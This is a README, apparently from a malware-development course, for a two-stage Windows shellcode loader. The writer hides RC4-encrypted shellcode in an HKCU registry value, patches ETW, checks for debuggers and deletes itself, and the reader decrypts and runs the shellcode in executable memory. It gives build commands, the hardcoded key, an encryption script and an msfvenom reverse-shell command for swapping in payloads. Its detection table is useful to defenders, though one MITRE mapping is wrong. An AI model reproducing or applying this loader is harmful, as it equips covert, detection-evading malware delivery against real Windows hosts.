# Registry-Based 2-Stage Loader (RegisteryWriter + RegisteryReader)

## Overview

This is a **2-stage payload delivery system** that uses the Windows Registry as a covert storage mechanism for encrypted shellcode. The system consists of two components:

1. **RegisteryWriter (Stage 1)** — Drops RC4-encrypted shellcode into a registry value and then self-destructs.
2. **RegisteryReader (Stage 2)** — Reads the encrypted shellcode from the registry, decrypts it in-memory, and executes it locally.

This technique is effective for evading disk-based detection because the payload never touches the disk as a standalone file. It is stored as a `REG_BINARY` value under `HKCU\Control Panel\MalDevAcademy`.

---

## Architecture

```
┌─────────────────┐         RC4 Encrypted Shellcode         ┌─────────────────┐
│  RegisteryWriter│  ─────────────────────────────────────► │   HKCU Registry │
│   (Stage 1)     │         Stored as REG_BINARY            │ Control Panel\  │
│                 │                                         │  MalDevAcademy  │
└─────────────────┘                                         └────────┬────────┘
       │ Self-Destruct                                               │
       ▼                                                              │
  [Writer.exe deleted]                                               │
                                                                     │
                                                                     ▼
                                                            ┌─────────────────┐
                                                            │  RegisteryReader│
                                                            │   (Stage 2)     │
                                                            │                 │
                                                            │  1. Read from   │
                                                            │     Registry    │
                                                            │  2. Decrypt     │
                                                            │     (RC4)       │
                                                            │  3. Execute     │
                                                            │     Shellcode   │
                                                            └─────────────────┘
```

---

## Stage 1: RegisteryWriter

### What It Does

The writer performs the following operations:

1. **Anti-Analysis Checks** (optional) — Detects debuggers via PEB checks and timing analysis.
2. **ETW Patching** (optional) — Patches `EtwEventWrite` in `ntdll.dll` with a `ret` instruction to blind Event Tracing for Windows.
3. **Registry Planting** — Writes the RC4-encrypted payload as a `REG_BINARY` value under `HKCU\Control Panel\MalDevAcademy`.
4. **Verification** — Reads the value back and compares it byte-for-byte to ensure integrity.
5. **Self-Destruction** — Deletes the writer executable from disk (via `MoveFileEx` with `MOVEFILE_DELAY_UNTIL_REBOOT` or a fallback `cmd /c del` command).

### Features

| Feature | Description |
|---------|-------------|
| Compile-time string obfuscation | All strings are XOR-encrypted at compile time and decrypted at runtime |
| Anti-debugging | PEB `BeingDebugged` flag, `NtGlobalFlag` heap checks, timing analysis |
| ETW patching | Blinds Windows event tracing by patching `EtwEventWrite` |
| Write verification | Reads back the registry value and verifies it matches the original payload |
| Self-deletion | Removes the writer binary from disk after successful deployment |
| Silent mode | Can be compiled with `-mwindows -DDEBUG=0` for no console window |

### File Structure

```
Directory: C:\Users\MALDEV01\source\repos\RegisteryWriter\x64\Release

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----          8/8/2026   3:32 PM          14336 RegisteryWriter.exe
-a----          8/8/2026   3:32 PM         634880 RegisteryWriter.pdb
```

### Build Commands

```bash
# Standard build (with console output)
x86_64-w64-mingw32-gcc -O2 -s -static -o RegisteryWriter.exe writer.c

# Silent build (no console window, no debug output)
x86_64-w64-mingw32-gcc -O2 -s -static -mwindows -DDEBUG=0 -o RegisteryWriter.exe writer.c
```

### Usage

```cmd
.\RegisteryWriter.exe
```

**Example Output:**

```
[writer] [i] writer starting (pid 5468)
[writer] [+] wrote 272 bytes
[writer] [+] verified 272 bytes match
[writer] [+] payload planted -> HKCU\Control Panel\MalDevAcademy
[writer] [+] self-delete armed
```

### ⚠️ Important: Self-Destruction

**The writer self-destructs after execution.** Once it runs successfully, the `RegisteryWriter.exe` file is deleted from disk. If you need to deploy the payload again, you must **rebuild or reinstall the writer**.

---

## Stage 2: RegisteryReader

### What It Does

The reader performs the following operations:

1. **Read from Registry** — Retrieves the RC4-encrypted shellcode from `HKCU\Control Panel\MalDevAcademy` using `RegGetValueA`.
2. **In-Memory Decryption** — Decrypts the shellcode using `SystemFunction032` (RC4) from `Advapi32.dll` with the hardcoded key.
3. **Local Execution** — Allocates RWX memory, copies the decrypted shellcode, and executes it via `CreateThread`.

### Features

| Feature | Description |
|---------|-------------|
| Registry reading | Reads payload size dynamically, then allocates and reads the full payload |
| RC4 decryption | Uses `SystemFunction032` (undocumented but stable API in `Advapi32.dll`) |
| In-memory execution | Allocates memory with `VirtualAlloc`, changes protection to `PAGE_EXECUTE_READWRITE`, and spawns a thread |
| Interactive execution | Press Enter to proceed through each step (read → decrypt → run → quit) |

### File Structure

After compilation, the reader binary is generated (similar to writer):

```
RegisteryReader.exe
RegisteryReader.pdb
```

### Build Command

```bash
x86_64-w64-mingw32-gcc -O2 -s -static -o RegisteryReader.exe reader.c
```

### Usage

```cmd
.\RegisteryReader.exe
```

**Example Output:**

```
[#] Press <Enter> To Read The Shellcode From The Registry...
[i] Reading Shellcode ... [+] DONE
[+] Payload Of Size [272] Read At : 0x000002AF9FAE0580
[#] Press <Enter> To Decrypt The Shellcode ...
[i] Decrypting Shellcode ... [+] DONE
[i] Allocated Memory At : 0x000002AF9FBD0000
[#] Press <Enter> To Run ...
[#] Press <Enter> To Quit ...
```

> After pressing Enter to run, the shellcode executes. In this demo, **calc.exe (Calculator)** is spawned as the payload.

---

## Changing the Payload

The default payload embedded in the writer is **`msfvenom` generated shellcode that executes `calc.exe`**. To use a different payload:

### Step 1: Generate New Shellcode

```bash
# Example: Generate raw shellcode for a different command
msfvenom -p windows/x64/exec CMD=notepad.exe -f raw -o notepad.bin

# Or generate a reverse shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f raw -o revshell.bin
```

### Step 2: Encrypt the Shellcode

Use the same RC4 key that is hardcoded in both `writer.c` and `reader.c`:

```c
unsigned char Rc4Key[] = {
    0x8B, 0x9E, 0x3F, 0xC0, 0x3E, 0x31, 0xBF, 0xCF,
    0xA5, 0x83, 0x7C, 0xC8, 0x6A, 0x61, 0x96, 0x9A
};
```

You can encrypt using Python:

```python
from Crypto.Cipher import ARC4

key = bytes([0x8B, 0x9E, 0x3F, 0xC0, 0x3E, 0x31, 0xBF, 0xCF,
             0xA5, 0x83, 0x7C, 0xC8, 0x6A, 0x61, 0x96, 0x9A])

with open("notepad.bin", "rb") as f:
    plaintext = f.read()

cipher = ARC4.new(key)
ciphertext = cipher.encrypt(plaintext)

# Print as C array
print("static const BYTE Payload[] = {")
for i in range(0, len(ciphertext), 16):
    line = ", ".join(f"0x{b:02X}" for b in ciphertext[i:i+16])
    print(f"    {line},")
print("};")
```

### Step 3: Update the Writer

Replace the `Payload[]` array in `writer.c` with your new encrypted shellcode bytes.

### Step 4: Rebuild

```bash
x86_64-w64-mingw32-gcc -O2 -s -static -o RegisteryWriter.exe writer.c
x86_64-w64-mingw32-gcc -O2 -s -static -o RegisteryReader.exe reader.c
```

> **Note:** The RC4 key must remain identical in both `writer.c` and `reader.c`. If you change the key, update it in both files.

---

## Key APIs Used

### Writer

| API | Purpose |
|-----|---------|
| `RegOpenKeyExA` | Open registry key for writing |
| `RegSetValueExA` | Write encrypted payload as `REG_BINARY` |
| `RegQueryValueExA` | Read back payload for verification |
| `RegCloseKey` | Close registry handle |
| `VirtualProtect` | Patch `EtwEventWrite` in `ntdll.dll` |
| `MoveFileExA` | Schedule self-deletion on reboot |
| `CreateProcessA` | Fallback self-deletion via `cmd /c del` |

### Reader

| API | Purpose |
|-----|---------|
| `RegGetValueA` | Read encrypted payload from registry |
| `SystemFunction032` | RC4 decryption via `Advapi32.dll` |
| `HeapAlloc` | Allocate buffer for payload |
| `VirtualAlloc` | Allocate executable memory |
| `VirtualProtect` | Change memory protection to `PAGE_EXECUTE_READWRITE` |
| `CreateThread` | Execute decrypted shellcode |
| `HeapFree` | Free allocated memory |

---

## Detection & Defense

| Detection Vector | Description |
|------------------|-------------|
| Registry monitoring | Creation of `REG_BINARY` values under `HKCU\Control Panel\MalDevAcademy` |
| ETW patching | Patching `EtwEventWrite` with `0xC3` (ret) is a high-fidelity indicator |
| Memory allocation | `VirtualAlloc` with `PAGE_EXECUTE_READWRITE` followed by `CreateThread` |
| Cross-process activity | `CreateRemoteThread` or suspicious parent-child process relationships |
| Timing analysis | Anti-debug loops that measure execution time can be flagged by EDR |

### MITRE ATT&CK Mapping

| Technique | ID |
|-----------|-----|
| Data Encrypted for Impact | **T1486** |
| Obfuscated Files or Information | **T1027** |
| Modify Registry | **T1112** |
| Process Injection | **T1055** |
| Indicator Removal on Host | **T1070** |

---

## Important Notes

- **Self-Destruction**: The writer deletes itself after execution. You must rebuild/reinstall it to deploy the payload again.
- **Registry Persistence**: The payload remains in the registry until manually deleted or the user profile is cleared.
- **Key Synchronization**: The RC4 key must be identical in both `writer.c` and `reader.c`. Changing one without the other will result in decryption failure.
- **Architecture**: Both writer and reader must be compiled for the same architecture as the target system (x64 recommended).
- **AV Evasion**: This is a **template-level** technique. Modern EDRs will detect the registry write, ETW patch, and RWX memory allocation. Use this for lab learning only.

---

## Credits

- **Concept:** Registry-based 2-Stage Payload Delivery
- **Tools:** RegisteryWriter + RegisteryReader
- **Educational Resource:** Maldev Academy

---

*This documentation is for educational and authorized red team research purposes only. Always ensure you have explicit permission before testing on any system you do not own.*
